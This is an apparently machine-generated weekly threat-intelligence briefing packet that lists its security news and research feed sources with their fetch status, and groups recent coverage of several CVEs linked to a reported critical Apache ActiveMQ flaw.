# PHANTOMSignal Briefing Packet

- Generated: 2026-12-29T11:11:00.342392+00:00
- Lookback hours: 168
- Lookback human: 7 days
- Total feeds: 175
- Feeds OK: 161
- Total items in window: 436
- Total clusters raw: 201
- Total clusters in packet: 80
- Dropped low score: 92
- Dropped overflow: 29

## Cohort metadata

### threat_research_primary
- Description: Primary vendor and research-team intelligence with strong technical depth.
- Source count: 43
- Weight: 10

### government_authoritative
- Description: Authoritative English-language public-sector sources for advisories, vulnerabilities, standards, and public guidance.
- Source count: 9
- Weight: 9

### vendor_security_advisories
- Description: First-party product security advisories: affected versions, fixes, and vendor-confirmed exploitation.
- Source count: 6
- Weight: 9

### offensive_vulnerability_research
- Description: High-signal vulnerability research, offensive security analysis, and exploitability-focused sources.
- Source count: 10
- Weight: 10

### detection_response_operations
- Description: Practitioner-oriented sources focused on detection, response, hunting, MDR, and security operations.
- Source count: 18
- Weight: 8

### cloud_identity_infrastructure
- Description: Cloud, identity, SaaS, and infrastructure security research with emphasis on modern attack surfaces.
- Source count: 9
- Weight: 7

### ai_security_agentic_risk
- Description: AI security, LLM exploitation, model integrity, agentic system risk, and AI governance sources.
- Source count: 7
- Weight: 6

### ransomware_ecrime_financial_crime
- Description: Cybercrime, ransomware, extortion, fraud, and illicit financial ecosystem reporting.
- Source count: 8
- Weight: 7

### cyber_news_breach_reporting
- Description: Cybersecurity news, breach reporting, and industry trend coverage. Useful for awareness, not sufficient alone for technical claims.
- Source count: 15
- Weight: 4

### policy_strategy_geopolitics
- Description: Policy, strategy, cyber norms, geopolitics, national security, and regulatory interpretation.
- Source count: 15
- Weight: 5

### practitioner_analysis
- Description: Independent practitioner, researcher, and analyst voices. Best used for framing, interpretation, and reality checks.
- Source count: 8
- Weight: 5

### reddit_practitioner_osint
- Description: Reddit-based practitioner chatter and operational OSINT. Useful for weak signals, field texture, and reality checks, but never sufficient alone for technical claims.
- Source count: 7
- Weight: 2

### software_supply_chain
- Description: Open-source package, CI/CD and API supply-chain attacks: malicious packages, compromised build pipelines, dependency abuse.
- Source count: 6
- Weight: 8

### vendor_research_secondary
- Description: Product-adjacent vendor blogs with occasional original research. Weighted below primary research; marketing posts are filtered out.
- Source count: 14
- Weight: 6

## Feed status

- **Microsoft Threat Intelligence** (threat_research_primary)
  - URL: https://www.microsoft.com/en-us/security/blog/topic/threat-intelligence/feed/
  - Status: ok
  - Item count: 10
  - In window count: 3
- **Unit 42** (threat_research_primary)
  - URL: https://unit42.paloaltonetworks.com/feed/
  - Status: ok
  - Item count: 15
  - In window count: 3
- **Microsoft Security Blog** (threat_research_primary)
  - URL: https://www.microsoft.com/en-us/security/blog/feed/
  - Status: ok
  - Item count: 10
  - In window count: 3
- **Trend Micro Research** (threat_research_primary)
  - URL: https://newsroom.trendmicro.com/news-releases?pagetemplate=rss&category=787
  - Status: ok
  - Item count: 25
  - In window count: 0
- **Sekoia** (threat_research_primary)
  - URL: https://blog.sekoia.io/feed/
  - Status: fetch_error
  - Item count: 0
  - In window count: 0
- **SentinelOne Labs** (threat_research_primary)
  - URL: https://www.sentinelone.com/labs/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **CrowdStrike** (threat_research_primary)
  - URL: https://www.crowdstrike.com/blog/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Check Point Research** (threat_research_primary)
  - URL: https://research.checkpoint.com/feed/
  - Status: ok
  - Item count: 15
  - In window count: 1
- **Recorded Future** (threat_research_primary)
  - URL: https://www.recordedfuture.com/feed
  - Status: ok
  - Item count: 50
  - In window count: 0
- **Citizen Lab** (threat_research_primary)
  - URL: https://citizenlab.ca/feed/
  - Status: ok
  - Item count: 10
  - In window count: 2
- **Kaspersky Securelist** (threat_research_primary)
  - URL: https://securelist.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 3
- **Cisco Talos** (threat_research_primary)
  - URL: https://feeds.feedburner.com/feedburner/Talos
  - Status: ok
  - Item count: 15
  - In window count: 0
- **Forcepoint X-Labs** (threat_research_primary)
  - URL: http://feeds.feedburner.com/forcepoint/YTuM
  - Status: ok
  - Item count: 10
  - In window count: 0
- **ESET WeLiveSecurity** (threat_research_primary)
  - URL: https://www.welivesecurity.com/en/rss/feed/
  - Status: ok
  - Item count: 100
  - In window count: 1
- **ClearSky CyberSecurity** (threat_research_primary)
  - URL: https://www.clearskysec.com/feed/
  - Status: ok
  - Item count: 9
  - In window count: 0
- **Nettitude Labs** (threat_research_primary)
  - URL: http://feeds.feedburner.com/NettitudeLabs
  - Status: ok
  - Item count: 10
  - In window count: 0
- **NETSCOUT ASERT** (threat_research_primary)
  - URL: https://www.netscout.com/rss.xml
  - Status: ok
  - Item count: 50
  - In window count: 2
- **Volexity** (threat_research_primary)
  - URL: https://www.volexity.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Cofense Blog** (threat_research_primary)
  - URL: https://cofense.com/feed/
  - Status: ok
  - Item count: 12
  - In window count: 0
- **Cybereason Blog** (threat_research_primary)
  - URL: https://www.cybereason.com/blog/rss.xml
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Intezer** (threat_research_primary)
  - URL: https://www.intezer.com/feed/
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **LevelBlue** (threat_research_primary)
  - URL: https://www.levelblue.com/blogs/levelblue-blog/rss.xml
  - Status: ok
  - Item count: 10
  - In window count: 2
- **Malwarebytes Blog** (threat_research_primary)
  - URL: https://blog.malwarebytes.com/feed/
  - Status: ok
  - Item count: 20
  - In window count: 7
- **Epic Turla - The Lost Reports** (threat_research_primary)
  - URL: https://feeds.feedburner.com/EpicTurla-TheLostReports?format=xml
  - Status: ok
  - Item count: 4
  - In window count: 0
- **Gen Digital** (threat_research_primary)
  - URL: https://www.gendigital.com/blog/rss/v1/blogs/rss.xml
  - Status: ok
  - Item count: 10
  - In window count: 1
- **Lab52** (threat_research_primary)
  - URL: https://feeds.feedburner.com/Lab52?format=xml
  - Status: ok
  - Item count: 6
  - In window count: 0
- **G Data SecurityBlog** (threat_research_primary)
  - URL: https://feeds.feedburner.com/GDataSecurityblogEnglish?format=xml
  - Status: ok
  - Item count: 10
  - In window count: 0
- **F5 Labs Threats** (threat_research_primary)
  - URL: https://www.f5.com/labs/rss-feeds/threats.xml
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Symantec Threat Intelligence (Broadcom)** (threat_research_primary)
  - URL: https://sed-cms.broadcom.com/rss/v1/blogs/rss.xml/221
  - Status: ok
  - Item count: 10
  - In window count: 1
- **Akamai Security Intelligence and Threat Research** (threat_research_primary)
  - URL: https://feeds.feedburner.com/akamai/sitr
  - Status: ok
  - Item count: 21
  - In window count: 0
- **EclecticIQ** (threat_research_primary)
  - URL: https://blog.eclecticiq.com/rss.xml
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Infoblox** (threat_research_primary)
  - URL: https://blogs.infoblox.com/feed/
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Objective-See** (threat_research_primary)
  - URL: https://objective-see.com/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 1
- **Bitdefender Labs** (threat_research_primary)
  - URL: https://www.bitdefender.com/nuxt/api/en-us/rss/labs/
  - Status: ok
  - Item count: 15
  - In window count: 0
- **NCSC UK** (government_authoritative)
  - URL: https://www.ncsc.gov.uk/api/1/services/v1/all-rss-feed.xml
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Silent Push** (threat_research_primary)
  - URL: https://www.silentpush.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 1
- **SANS Internet Storm Center** (government_authoritative)
  - URL: https://isc.sans.edu/rssfeed_full.xml
  - Status: ok
  - Item count: 10
  - In window count: 4
- **ASEC Blog - AhnLab** (threat_research_primary)
  - URL: https://asec.ahnlab.com/en/feed/
  - Status: ok
  - Item count: 30
  - In window count: 3
- **BAE Systems Threat Research** (threat_research_primary)
  - URL: http://baesystemsai.blogspot.com/feeds/posts/default?alt=rss
  - Status: ok
  - Item count: 15
  - In window count: 0
- **Canadian Centre for Cyber Security** (government_authoritative)
  - URL: https://www.cyber.gc.ca/api/cccs/rss/v1/get?feed=alerts_advisories&lang=en
  - Status: ok
  - Item count: 50
  - In window count: 12
- **Okta - Threat Intelligence** (threat_research_primary)
  - URL: https://www.okta.com/blog/threat-intelligence.rss
  - Status: ok
  - Item count: 15
  - In window count: 0
- **FBI IC3 Industry Alerts** (government_authoritative)
  - URL: https://www.ic3.gov/rssIndustry.xml
  - Status: ok
  - Item count: 5
  - In window count: 0
- **ANY.RUN** (threat_research_primary)
  - URL: https://any.run/cybersecurity-blog/feed/
  - Status: ok
  - Item count: 10
  - In window count: 2
- **CERT-UA** (government_authoritative)
  - URL: https://cert.gov.ua/api/articles/rss
  - Status: ok
  - Item count: 9
  - In window count: 0
- **Dr.Web** (threat_research_primary)
  - URL: https://news.drweb.com/rss/get/?c=23
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Group-IB Blog** (threat_research_primary)
  - URL: https://feeds.feedburner.com/group-ib/gZDC?format=xml
  - Status: ok
  - Item count: 100
  - In window count: 0
- **Palo Alto Networks Security Advisories** (vendor_security_advisories)
  - URL: https://security.paloaltonetworks.com/rss.xml
  - Status: ok
  - Item count: 25
  - In window count: 3
- **JPCERT/CC Blog** (government_authoritative)
  - URL: https://blogs.jpcert.or.jp/en/atom.xml
  - Status: ok
  - Item count: 15
  - In window count: 0
- **Rockwell Security Advisories** (vendor_security_advisories)
  - URL: https://www.rockwellautomation.com/bin/rss/security-advisories.xml
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **CERT Poland** (government_authoritative)
  - URL: https://www.cert.pl/en/feed/
  - Status: ok
  - Item count: 100
  - In window count: 4
- **PortSwigger Research** (offensive_vulnerability_research)
  - URL: https://portswigger.net/research/rss
  - Status: ok
  - Item count: 40
  - In window count: 1
- **Fortinet PSIRT** (vendor_security_advisories)
  - URL: https://filestore.fortinet.com/fortiguard/rss/ir.xml
  - Status: ok
  - Item count: 50
  - In window count: 0
- **AWS Security Bulletins** (vendor_security_advisories)
  - URL: https://aws.amazon.com/security/security-bulletins/rss/feed/
  - Status: ok
  - Item count: 26
  - In window count: 1
- **Horizon3 Attack Research** (offensive_vulnerability_research)
  - URL: https://horizon3.ai/feed/
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **McAfee Securing Tomorrow** (threat_research_primary)
  - URL: https://www.mcafee.com/blogs/feed
  - Status: fetch_error
  - Item count: 0
  - In window count: 0
- **Google Project Zero** (offensive_vulnerability_research)
  - URL: https://googleprojectzero.blogspot.com/feeds/posts/default
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Assetnote** (offensive_vulnerability_research)
  - URL: https://www.assetnote.io/resources/research/rss.xml
  - Status: ok
  - Item count: 78
  - In window count: 0
- **GitHub Security Lab** (offensive_vulnerability_research)
  - URL: https://github.blog/category/security/feed/
  - Status: ok
  - Item count: 10
  - In window count: 2
- **Google Cloud Threat Intelligence** (threat_research_primary)
  - URL: https://cloudblog.withgoogle.com/topics/threat-intelligence/rss/
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Red Canary** (detection_response_operations)
  - URL: https://redcanary.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Exploit-DB** (offensive_vulnerability_research)
  - URL: https://www.exploit-db.com/rss.xml
  - Status: ok
  - Item count: 50
  - In window count: 0
- **watchTowr Labs** (offensive_vulnerability_research)
  - URL: https://labs.watchtowr.com/rss/
  - Status: ok
  - Item count: 15
  - In window count: 0
- **The DFIR Report** (detection_response_operations)
  - URL: https://thedfirreport.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Cisco PSIRT** (vendor_security_advisories)
  - URL: https://sec.cloudapps.cisco.com/security/center/psirtrss20/CiscoSecurityAdvisory.xml
  - Status: ok
  - Item count: 50
  - In window count: 0
- **Trail of Bits** (offensive_vulnerability_research)
  - URL: https://blog.trailofbits.com/feed/
  - Status: ok
  - Item count: 20
  - In window count: 2
- **Calif Blog** (offensive_vulnerability_research)
  - URL: https://blog.calif.io/feed
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Black Hills Information Security** (detection_response_operations)
  - URL: https://www.blackhillsinfosec.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Active Countermeasures** (detection_response_operations)
  - URL: https://www.activecountermeasures.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **CISA Advisories** (government_authoritative)
  - URL: https://www.cisa.gov/cybersecurity-advisories/all.xml
  - Status: ok
  - Item count: 30
  - In window count: 3
- **Rapid7** (offensive_vulnerability_research)
  - URL: https://www.rapid7.com/blog/rss/
  - Status: ok
  - Item count: 20
  - In window count: 1
- **TrustedSec** (detection_response_operations)
  - URL: https://www.trustedsec.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Proofpoint Threat Insight** (detection_response_operations)
  - URL: https://www.proofpoint.com/us/rss.xml
  - Status: ok
  - Item count: 10
  - In window count: 1
- **SpecterOps** (detection_response_operations)
  - URL: https://medium.com/feed/specter-ops-posts
  - Status: ok
  - Item count: 10
  - In window count: 0
- **German BfV (Verfassungsschutz)** (government_authoritative)
  - URL: https://www.verfassungsschutz.de/SiteGlobals/Functions/RSSNewsFeed/AlleMeldungen.xml
  - Status: ok
  - Item count: 100
  - In window count: 0
- **Expel** (detection_response_operations)
  - URL: https://expel.com/blog/rss.xml/
  - Status: ok
  - Item count: 10
  - In window count: 1
- **Arctic Wolf** (detection_response_operations)
  - URL: https://arcticwolf.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Sophos X-Ops** (detection_response_operations)
  - URL: https://news.sophos.com/en-us/category/threat-research/feed/
  - Status: ok
  - Item count: 15
  - In window count: 0
- **Sucuri Blog** (detection_response_operations)
  - URL: https://blog.sucuri.net/feed
  - Status: ok
  - Item count: 11
  - In window count: 1
- **Security Risk Advisors** (detection_response_operations)
  - URL: https://sra.io/feed/
  - Status: ok
  - Item count: 10
  - In window count: 3
- **Sysdig** (detection_response_operations)
  - URL: https://sysdig.com/feed/
  - Status: ok
  - Item count: 100
  - In window count: 0
- **Datadog Security Labs** (cloud_identity_infrastructure)
  - URL: https://securitylabs.datadoghq.com/rss/feed.xml
  - Status: ok
  - Item count: 30
  - In window count: 0
- **Orca Security Research** (cloud_identity_infrastructure)
  - URL: https://orca.security/resources/blog/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **JUMPSEC** (detection_response_operations)
  - URL: https://www.jumpsec.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Microsoft Security Update Guide** (vendor_security_advisories)
  - URL: https://api.msrc.microsoft.com/update-guide/rss
  - Status: ok
  - Item count: 100
  - In window count: 80
- **Permiso Security** (cloud_identity_infrastructure)
  - URL: https://permiso.io/blog/rss.xml
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Huntress** (detection_response_operations)
  - URL: https://www.huntress.com/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 7
- **Pulsedive** (detection_response_operations)
  - URL: https://blog.pulsedive.com/rss/
  - Status: ok
  - Item count: 15
  - In window count: 0
- **AWS Security Blog** (cloud_identity_infrastructure)
  - URL: https://aws.amazon.com/blogs/security/feed/
  - Status: ok
  - Item count: 20
  - In window count: 2
- **Vectra** (detection_response_operations)
  - URL: https://www.vectra.ai/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 1
- **Protect AI** (ai_security_agentic_risk)
  - URL: https://protectai.com/blog/rss.xml
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Cloudflare Security** (cloud_identity_infrastructure)
  - URL: https://blog.cloudflare.com/tag/security/rss/
  - Status: ok
  - Item count: 20
  - In window count: 2
- **Cloudflare Radar** (cloud_identity_infrastructure)
  - URL: https://blog.cloudflare.com/tag/cloudflare-radar/rss/
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Simon Willison** (ai_security_agentic_risk)
  - URL: https://simonwillison.net/atom/everything/
  - Status: ok
  - Item count: 30
  - In window count: 14
- **Google DeepMind Blog** (ai_security_agentic_risk)
  - URL: https://deepmind.google/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 2
- **OpenSSF Blog** (ai_security_agentic_risk)
  - URL: https://openssf.org/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Wiz Research** (cloud_identity_infrastructure)
  - URL: https://www.wiz.io/feed/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 2
- **Chainalysis** (ransomware_ecrime_financial_crime)
  - URL: https://www.chainalysis.com/blog/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Coveware** (ransomware_ecrime_financial_crime)
  - URL: https://www.coveware.com/blog?format=rss
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Interconnects** (ai_security_agentic_risk)
  - URL: https://www.interconnects.ai/feed
  - Status: ok
  - Item count: 20
  - In window count: 0
- **GreyNoise** (cloud_identity_infrastructure)
  - URL: https://www.greynoise.io/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 0
- **The Record** (cyber_news_breach_reporting)
  - URL: https://therecord.media/feed
  - Status: ok
  - Item count: 5
  - In window count: 5
- **BleepingComputer** (cyber_news_breach_reporting)
  - URL: https://www.bleepingcomputer.com/feed/
  - Status: ok
  - Item count: 15
  - In window count: 15
- **BankInfoSecurity** (ransomware_ecrime_financial_crime)
  - URL: https://www.bankinfosecurity.com/rss-feeds
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Intel 471** (ransomware_ecrime_financial_crime)
  - URL: https://intel471.com/blog/feed
  - Status: ok
  - Item count: 50
  - In window count: 1
- **AI Snake Oil** (ai_security_agentic_risk)
  - URL: https://www.aisnakeoil.com/feed
  - Status: ok
  - Item count: 20
  - In window count: 0
- **SecurityWeek** (cyber_news_breach_reporting)
  - URL: https://www.securityweek.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **Cyble** (ransomware_ecrime_financial_crime)
  - URL: https://cyble.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 3
- **Team Cymru** (ransomware_ecrime_financial_crime)
  - URL: https://www.team-cymru.com/post/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 0
- **CyberScoop** (cyber_news_breach_reporting)
  - URL: https://cyberscoop.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **Google Cloud Security** (cloud_identity_infrastructure)
  - URL: https://cloudblog.withgoogle.com/rss/
  - Status: ok
  - Item count: 20
  - In window count: 1
- **Infostealers by Hudson Rock** (ransomware_ecrime_financial_crime)
  - URL: https://www.infostealers.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 3
- **Cyber Security News** (cyber_news_breach_reporting)
  - URL: https://cybersecuritynews.com/feed/
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Help Net Security** (cyber_news_breach_reporting)
  - URL: https://www.helpnetsecurity.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **Flashpoint** (ransomware_ecrime_financial_crime)
  - URL: https://flashpoint.io/blog/feed/
  - Status: ok
  - Item count: 29
  - In window count: 2
- **GBHackers** (cyber_news_breach_reporting)
  - URL: https://gbhackers.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **Ars Technica - Security** (cyber_news_breach_reporting)
  - URL: https://arstechnica.com/tag/security/feed/
  - Status: ok
  - Item count: 20
  - In window count: 3
- **Dark Reading** (cyber_news_breach_reporting)
  - URL: https://www.darkreading.com/rss.xml
  - Status: ok
  - Item count: 50
  - In window count: 12
- **WIRED - Security** (cyber_news_breach_reporting)
  - URL: https://www.wired.com/feed/category/security/latest/rss
  - Status: ok
  - Item count: 20
  - In window count: 8
- **Crisis Group** (policy_strategy_geopolitics)
  - URL: https://www.crisisgroup.org/rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Security Affairs** (cyber_news_breach_reporting)
  - URL: https://securityaffairs.com/feed
  - Status: ok
  - Item count: 10
  - In window count: 10
- **RealClearWorld** (policy_strategy_geopolitics)
  - URL: https://www.realclearworld.com/index.xml
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Deutsche Telekom** (cyber_news_breach_reporting)
  - URL: https://www.telekom.com/service/rss/1714/feed.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Foreign Affairs - Geopolitics** (policy_strategy_geopolitics)
  - URL: https://www.foreignaffairs.com/feeds/topic/Geopolitics/rss.xml
  - Status: ok
  - Item count: 0
  - In window count: 0
- **United Nations News** (policy_strategy_geopolitics)
  - URL: https://news.un.org/feed/subscribe/en/news/all/rss.xml
  - Status: ok
  - Item count: 1
  - In window count: 1
- **Embrace the Red** (ai_security_agentic_risk)
  - URL: https://embracethered.com/blog/index.xml
  - Status: ok
  - Item count: 100
  - In window count: 1
- **Al Jazeera English** (policy_strategy_geopolitics)
  - URL: https://www.aljazeera.com/xml/rss/all.xml
  - Status: ok
  - Item count: 0
  - In window count: 0
- **The Hacker News** (cyber_news_breach_reporting)
  - URL: https://feeds.feedburner.com/TheHackersNews
  - Status: ok
  - Item count: 50
  - In window count: 50
- **Financial Times - Geopolitics** (policy_strategy_geopolitics)
  - URL: https://www.ft.com/geopolitics?format=rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Morning Brew** (cyber_news_breach_reporting)
  - URL: https://www.morningbrew.com/feed
  - Status: ok
  - Item count: 2
  - In window count: 1
- **The New York Times - World** (policy_strategy_geopolitics)
  - URL: https://rss.nytimes.com/services/xml/rss/nyt/World.xml
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Infosecurity Magazine** (cyber_news_breach_reporting)
  - URL: https://www.infosecurity-magazine.com/rss/news/
  - Status: ok
  - Item count: 100
  - In window count: 9
- **The Guardian - World** (policy_strategy_geopolitics)
  - URL: https://www.theguardian.com/world/rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Russia Decoded - Podcast** (policy_strategy_geopolitics)
  - URL: https://media.rss.com/russian-news-decoded/feed.xml
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Just Security** (policy_strategy_geopolitics)
  - URL: https://www.justsecurity.org/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **South China Morning Post** (policy_strategy_geopolitics)
  - URL: https://www.scmp.com/rss/91/feed/
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Geopolitical Futures** (policy_strategy_geopolitics)
  - URL: https://geopoliticalfutures.com/feed/
  - Status: ok
  - Item count: 1
  - In window count: 1
- **US Congressional Hearings** (policy_strategy_geopolitics)
  - URL: https://www.govinfo.gov/rss/chrg.xml
  - Status: ok
  - Item count: 5
  - In window count: 5
- **ReliefWeb** (policy_strategy_geopolitics)
  - URL: https://reliefweb.int/updates/rss.xml?advanced-search=%28PC121%29
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Reddit r/netsec** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/netsec/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Schneier on Security** (practitioner_analysis)
  - URL: https://www.schneier.com/feed/atom/
  - Status: ok
  - Item count: 10
  - In window count: 4
- **Reddit r/cybersecurity** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/cybersecurity/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **NK PRO** (policy_strategy_geopolitics)
  - URL: https://www.nknews.org/pro/feed/
  - Status: ok
  - Item count: 10
  - In window count: 6
- **Reddit r/blueteamsec** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/blueteamsec/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Troy Hunt** (practitioner_analysis)
  - URL: https://www.troyhunt.com/rss/
  - Status: ok
  - Item count: 15
  - In window count: 0
- **Reddit r/sysadmin** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/sysadmin/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Reddit r/msp** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/msp/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Graham Cluley** (practitioner_analysis)
  - URL: https://grahamcluley.com/feed/
  - Status: ok
  - Item count: 20
  - In window count: 3
- **Reddit r/netsecstudents** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/netsecstudents/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **Reddit r/AskNetsec** (reddit_practitioner_osint)
  - URL: https://www.reddit.com/r/AskNetsec/.rss
  - Status: ok
  - Item count: 0
  - In window count: 0
- **SupplyChainAttack** (software_supply_chain)
  - URL: https://supplychainattack.org/feed.xml
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Krebs on Security** (practitioner_analysis)
  - URL: https://krebsonsecurity.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Virus Bulletin** (practitioner_analysis)
  - URL: https://www.virusbulletin.com/rss
  - Status: ok
  - Item count: 10
  - In window count: 0
- **Aryaka** (vendor_research_secondary)
  - URL: https://www.aryaka.com/blog/feed/
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **Cyren** (vendor_research_secondary)
  - URL: https://www.cyren.com/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **Socket** (software_supply_chain)
  - URL: https://socket.dev/api/blog/feed.atom
  - Status: ok
  - Item count: 10
  - In window count: 3
- **JFrog** (software_supply_chain)
  - URL: https://research.jfrog.com/rss.xml
  - Status: ok
  - Item count: 9
  - In window count: 1
- **Barracuda** (vendor_research_secondary)
  - URL: https://blog.barracuda.com/feed
  - Status: ok
  - Item count: 10
  - In window count: 3
- **tl;dr sec** (practitioner_analysis)
  - URL: https://tldrsec.com/feed.xml
  - Status: ok
  - Item count: 20
  - In window count: 0
- **Risky Business News** (practitioner_analysis)
  - URL: https://risky.biz/feeds/risky-business-news/
  - Status: ok
  - Item count: 100
  - In window count: 0
- **Brandefense** (vendor_research_secondary)
  - URL: https://brandefense.io/feed/
  - Status: ok
  - Item count: 10
  - In window count: 10
- **BforeAI** (vendor_research_secondary)
  - URL: https://bfore.ai/feed/
  - Status: ok
  - Item count: 10
  - In window count: 2
- **Aikido Security** (software_supply_chain)
  - URL: https://www.aikido.dev/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 3
- **Mimecast** (vendor_research_secondary)
  - URL: https://www.mimecast.com/blog/rss/
  - Status: parse_error
  - Item count: 0
  - In window count: 0
- **SecurityScorecard** (vendor_research_secondary)
  - URL: https://securityscorecard.com/feed/
  - Status: ok
  - Item count: 1
  - In window count: 0
- **BushidoToken** (practitioner_analysis)
  - URL: https://blog.bushidotoken.net/feeds/posts/default?alt=rss
  - Status: ok
  - Item count: 25
  - In window count: 0
- **StepSecurity** (software_supply_chain)
  - URL: https://www.stepsecurity.io/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 7
- **Netskope** (vendor_research_secondary)
  - URL: https://www.netskope.com/feed
  - Status: ok
  - Item count: 20
  - In window count: 1
- **ThreatMon** (vendor_research_secondary)
  - URL: https://threatmon.io/feed/
  - Status: ok
  - Item count: 10
  - In window count: 6
- **CloudSEK** (vendor_research_secondary)
  - URL: https://www.cloudsek.com/blog/rss.xml
  - Status: ok
  - Item count: 100
  - In window count: 0
- **IRONSCALES** (vendor_research_secondary)
  - URL: https://ironscales.com/threat-intelligence/rss.xml
  - Status: ok
  - Item count: 50
  - In window count: 3
- **Zscaler Blog** (vendor_research_secondary)
  - URL: https://www.zscaler.com/blogs/feeds
  - Status: ok
  - Item count: 50
  - In window count: 4
- **Elastic Security Labs** (detection_response_operations)
  - URL: https://www.elastic.co/security-labs/rss/feed.xml
  - Status: ok
  - Item count: 100
  - In window count: 2
- **WatchGuard - Secplicity** (vendor_research_secondary)
  - URL: https://www.watchguard.com/wgrd-security-hub/secplicity-blog/feed
  - Status: ok
  - Item count: 100
  - In window count: 2
- **Seqrite** (vendor_research_secondary)
  - URL: https://www.seqrite.com/blog/feed/
  - Status: ok
  - Item count: 10
  - In window count: 0
- **API Security News** (software_supply_chain)
  - URL: https://apisecurity.io/feed/index.xml
  - Status: ok
  - Item count: 100
  - In window count: 0

## Affinity groups (themes)

### CVE-2026-149118 exploitation activity
- Anchor signal: CVE-2026-149118
- Theme key: cve-2026-149118
- Cluster count: 2
- Article count: 2
- Cohesion: 0.762
- Shared strong signals: CVE-2026-149118
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - cve_ids: CVE-2026-137445, CVE-2026-149118, CVE-2026-149146
  - urgency_signals: preauth_unauth, no_patch_yet
- Cluster IDs: 04280dec9e, 5239d804a4
- Links:
  - https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html#new_tab
  - https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html

### CVE-2026-137445 exploitation activity
- Anchor signal: CVE-2026-137445
- Theme key: cve-2026-137445
- Cluster count: 2
- Article count: 2
- Cohesion: 0.762
- Shared strong signals: CVE-2026-137445
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - cve_ids: CVE-2026-137445, CVE-2026-149118, CVE-2026-149146
  - urgency_signals: preauth_unauth, no_patch_yet
- Cluster IDs: 04280dec9e, 5239d804a4
- Links:
  - https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html#new_tab
  - https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html

### CVE-2026-149146 exploitation activity
- Anchor signal: CVE-2026-149146
- Theme key: cve-2026-149146
- Cluster count: 2
- Article count: 2
- Cohesion: 0.762
- Shared strong signals: CVE-2026-149146
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - cve_ids: CVE-2026-137445, CVE-2026-149118, CVE-2026-149146
  - urgency_signals: preauth_unauth, no_patch_yet
